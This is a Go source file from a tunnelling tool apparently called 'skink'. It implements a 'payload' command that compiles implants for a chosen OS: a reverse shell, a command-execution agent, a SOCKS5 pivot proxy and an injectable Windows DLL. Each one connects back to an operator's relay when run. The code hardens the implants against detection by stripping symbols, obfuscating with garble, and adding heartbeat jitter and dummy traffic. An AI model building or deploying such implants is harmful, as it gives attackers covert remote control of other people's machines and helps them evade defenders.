//go:build !notunnel

package cli

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"

	"github.com/schollz/cli/v2"
)

// commonPayloadFlags are the flags shared by all payload subcommands.
func commonPayloadFlags() []cli.Flag {
	return []cli.Flag{
		&cli.StringFlag{Name: "relay", Value: "127.0.0.1:9090", Usage: "tunnel relay server address", EnvVars: []string{"SKINK_RELAY"}},
		&cli.StringFlag{Name: "pass", Value: "pass123", Usage: "relay password", EnvVars: []string{"SKINK_PASS"}},
		&cli.StringFlag{Name: "subdomain", Value: "", Usage: "requested subdomain for the tunnel (random if empty)", EnvVars: []string{"SKINK_TUNNEL_SUBDOMAIN"}},
		&cli.StringFlag{Name: "password", Value: "", Usage: "tunnel password for Basic Auth", EnvVars: []string{"SKINK_TUNNEL_PASSWORD"}},
		&cli.StringFlag{Name: "transport", Value: "tcp", Usage: "transport protocol (tcp, wss, quic)", EnvVars: []string{"SKINK_TUNNEL_TRANSPORT"}},
		&cli.IntFlag{Name: "heartbeat", Value: 30, Usage: "heartbeat interval in seconds", EnvVars: []string{"SKINK_HEARTBEAT_INTERVAL"}},
		&cli.Float64Flag{Name: "jitter", Value: 0.4, Usage: "heartbeat jitter fraction (0.0-1.0)", EnvVars: []string{"SKINK_HEARTBEAT_JITTER"}},
		&cli.StringFlag{Name: "dummy-traffic", Value: "", Usage: "send dummy heartbeat padding at this interval (e.g. 5s, 1m)", EnvVars: []string{"SKINK_DUMMY_TRAFFIC"}},
		&cli.StringFlag{Name: "outfile", Aliases: []string{"o"}, Value: "", Usage: "output path for the binary (default: auto-named in current dir)"},
		&cli.StringFlag{Name: "os", Value: runtime.GOOS, Usage: "target OS (linux, windows, darwin)"},
		&cli.StringFlag{Name: "arch", Value: runtime.GOARCH, Usage: "target architecture (amd64, arm64, 386, arm)"},
		&cli.BoolFlag{Name: "garble", Usage: "obfuscate with garble (-literals -tiny -seed=random, requires 'go install mvdan.cc/garble@latest')"},
	}
}

// payloadFlagsForSocks returns additional flags specific to socks payload.
func payloadFlagsForSocks() []cli.Flag {
	return []cli.Flag{
		&cli.StringFlag{Name: "socks5-port", Value: "1080", Usage: "local SOCKS5 listener port", EnvVars: []string{"SKINK_SOCKS5_PORT"}},
	}
}

// registerPayloadCommands adds the `skink payload` command tree.
func registerPayloadCommands(commands *[]*cli.Command) {
	*commands = append(*commands, &cli.Command{
		Name:  "payload",
		Usage: "generate a deployable tunnel payload binary",
		Description: "Compiles a standalone payload binary with baked-in relay config. " +
			"Payloads auto-connect to your relay on execution. " +
			"Supports cross-compilation and garble obfuscation. " +
			"Run 'skink payload <type> --help' for per-type options.",
		HelpName: "skink payload",
		Subcommands: []*cli.Command{
			{
				Name:        "shell",
				Usage:       "generate a reverse shell payload",
				Description: "Creates a binary that opens a reverse shell through the tunnel relay. The payload starts a local shell listener and registers a TCP tunnel. Connect with any TCP client to the relay's public port for shell access.",
				HelpName:    "skink payload shell",
				Flags:       commonPayloadFlags(),
				Action:      payloadShellCmd,
			},
			{
				Name:        "exec",
				Usage:       "generate a command execution agent payload",
				Description: "Creates a binary that accepts single-line commands through the tunnel. Each command is executed via /bin/sh -c (or cmd.exe /c on Windows). Output is returned followed by ---END---. Use with 'skink exec' or any TCP client.",
				HelpName:    "skink payload exec",
				Flags:       commonPayloadFlags(),
				Action:      payloadExecCmd,
			},
			{
				Name:        "socks",
				Usage:       "generate a SOCKS5 proxy payload",
				Description: "Creates a binary that registers as a SOCKS5 tunnel on the relay. The relay exposes a public TCP port that operators can use as a SOCKS5 proxy for pivoting. No local listener is needed on the target.",
				HelpName:    "skink payload socks",
				Flags:       append(commonPayloadFlags(), payloadFlagsForSocks()...),
				Action:      payloadSocksCmd,
			},
			{
				Name:        "dll",
				Usage:       "generate a Windows DLL payload (reverse shell)",
				Description: "Builds a Windows DLL (c-shared) that connects back through the relay when loaded. Exports StartTunnel(). Load via PowerShell [DllImport] or DLL injection. Requires CGO and a cross-compiler (mingw-w64) for cross-builds.",
				HelpName:    "skink payload dll",
				Flags:       commonPayloadFlags(),
				Action:      payloadDllCmd,
			},
		},
	})
}

func payloadShellCmd(c *cli.Context) error {
	return buildPayload("shell", c)
}

func payloadExecCmd(c *cli.Context) error {
	return buildPayload("exec", c)
}

func payloadSocksCmd(c *cli.Context) error {
	return buildPayload("socks", c)
}

func payloadDllCmd(c *cli.Context) error {
	// DLL is Windows-specific: default --os to windows if not explicitly set
	if !c.IsSet("os") {
		_ = c.Set("os", "windows")
	}
	return buildPayload("dll", c)
}

func buildPayload(ptype string, c *cli.Context) error {
	// Resolve project root (directory containing go.mod).
	// Must be run from within the skink source tree on this machine.
	root, err := findGoModRoot()
	if err != nil {
		return fmt.Errorf("skink payload must be run from the skink source tree (containing go.mod): %w", err)
	}

	// Determine output path
	outPath := c.String("outfile")
	if outPath == "" {
		targetOS := c.String("os")
		suffix := ""
		switch {
		case ptype == "dll" && targetOS == "windows":
			suffix = ".dll"
		case ptype == "dll" && targetOS == "darwin":
			suffix = ".dylib"
		case ptype == "dll":
			suffix = ".so" // linux or other unix
		case targetOS == "windows":
			suffix = ".exe"
		}
		outPath = filepath.Join(".", fmt.Sprintf("skink-payload-%s%s", ptype, suffix))
	}

	targetOS := c.String("os")
	targetArch := c.String("arch")

	// Build ldflags injection from config values
	ldflags := buildLdflags(ptype, c)

	// Build go build args
	args := []string{"build"}

	// Cross-compile env
	env := append(os.Environ(),
		fmt.Sprintf("GOOS=%s", targetOS),
		fmt.Sprintf("GOARCH=%s", targetArch),
	)

	// DLL needs CGO and -buildmode=c-shared
	if ptype == "dll" {
		env = append(env, "CGO_ENABLED=1")
		args = append(args, "-buildmode=c-shared")
	} else {
		env = append(env, "CGO_ENABLED=0")
	}

	args = append(args, "-ldflags", ldflags, "-o", outPath)
	args = append(args, fmt.Sprintf("./cmd/payload-%s/", ptype))

	// Garble mode
	if c.Bool("garble") {
		return buildWithGarble(root, args, env, ptype, outPath)
	}

	return buildWithGo(root, args, env, ptype, outPath)
}

func buildLdflags(ptype string, c *cli.Context) string {
	// Go's -ldflags requires the -X prefix for string variable injection;
	// bare main.var=value is silently ignored. Without -X every payload
	// would be built with the hardcoded defaults in cmd/payload-*/main.go.
	vars := []string{
		fmt.Sprintf("-X main.relayAddr=%s", c.String("relay")),
		fmt.Sprintf("-X main.relayPass=%s", c.String("pass")),
		fmt.Sprintf("-X main.subdomain=%s", c.String("subdomain")),
		fmt.Sprintf("-X main.password=%s", c.String("password")),
		fmt.Sprintf("-X main.transport=%s", c.String("transport")),
		fmt.Sprintf("-X main.heartbeatSec=%d", c.Int("heartbeat")),
		fmt.Sprintf("-X main.jitterStr=%.2f", c.Float64("jitter")),
		fmt.Sprintf("-X main.dummyTraffic=%s", c.String("dummy-traffic")),
	}
	if ptype == "socks" {
		vars = append(vars, fmt.Sprintf("-X main.socks5Port=%s", c.String("socks5-port")))
	}
	// -s: strip symbol table; -w: strip DWARF debug info
	// Both reduce binary size and remove easy static-analysis artifacts.
	return strings.Join(vars, " ") + " -s -w"
}

func buildWithGo(root string, args []string, env []string, ptype, outPath string) error {
	cmd := exec.Command("go", args...)
	cmd.Env = env
	cmd.Dir = root
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	targetOS := envVar(env, "GOOS")
	targetArch := envVar(env, "GOARCH")
	fmt.Printf("building %s payload for %s/%s...\n", ptype, targetOS, targetArch)
	if err := cmd.Run(); err != nil {
		return fmt.Errorf("go build failed: %w", err)
	}
	fmt.Printf("payload written to %s\n", outPath)
	if ptype == "dll" {
		hPath := strings.TrimSuffix(outPath, ".dll") + ".h"
		if _, err := os.Stat(hPath); err == nil {
			fmt.Printf("  C header: %s\n", hPath)
		}
	}
	return nil
}

func buildWithGarble(root string, args []string, env []string, ptype, outPath string) error {
	// garble requires flags to precede the subcommand:
	//   garble -literals -tiny -seed=random build <go build args...>
	garbleArgs := []string{"-literals", "-tiny", "-seed=random"}
	// args is ["build", "-ldflags", ..., "-o", outPath, "./cmd/payload-X/"] —
	// keep everything from the "build" subcommand onward.
	buildIdx := 0
	for i, a := range args {
		if a == "build" {
			buildIdx = i
			break
		}
	}
	garbleArgs = append(garbleArgs, args[buildIdx:]...)
	cmd := exec.Command("garble", garbleArgs...)
	cmd.Env = append(env, "GARBLE_EXPERIMENTAL_CONTROLFLOW=1")
	cmd.Dir = root
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	targetOS := envVar(env, "GOOS")
	targetArch := envVar(env, "GOARCH")
	fmt.Printf("building %s payload (garble obfuscated) for %s/%s...\n", ptype, targetOS, targetArch)
	if err := cmd.Run(); err != nil {
		return fmt.Errorf("garble build failed (is garble installed? 'go install mvdan.cc/garble@latest'): %w", err)
	}
	fmt.Printf("payload written to %s\n", outPath)
	return nil
}

// findGoModRoot searches upward from the working directory for a go.mod file.
func findGoModRoot() (string, error) {
	dir, err := os.Getwd()
	if err != nil {
		return "", err
	}
	for {
		if _, err := os.Stat(filepath.Join(dir, "go.mod")); err == nil {
			return dir, nil
		}
		parent := filepath.Dir(dir)
		if parent == dir {
			return "", fmt.Errorf("go.mod not found in any parent directory")
		}
		dir = parent
	}
}

func envVar(env []string, key string) string {
	prefix := key + "="
	for _, e := range env {
		if strings.HasPrefix(e, prefix) {
			return strings.TrimPrefix(e, prefix)
		}
	}
	return ""
}
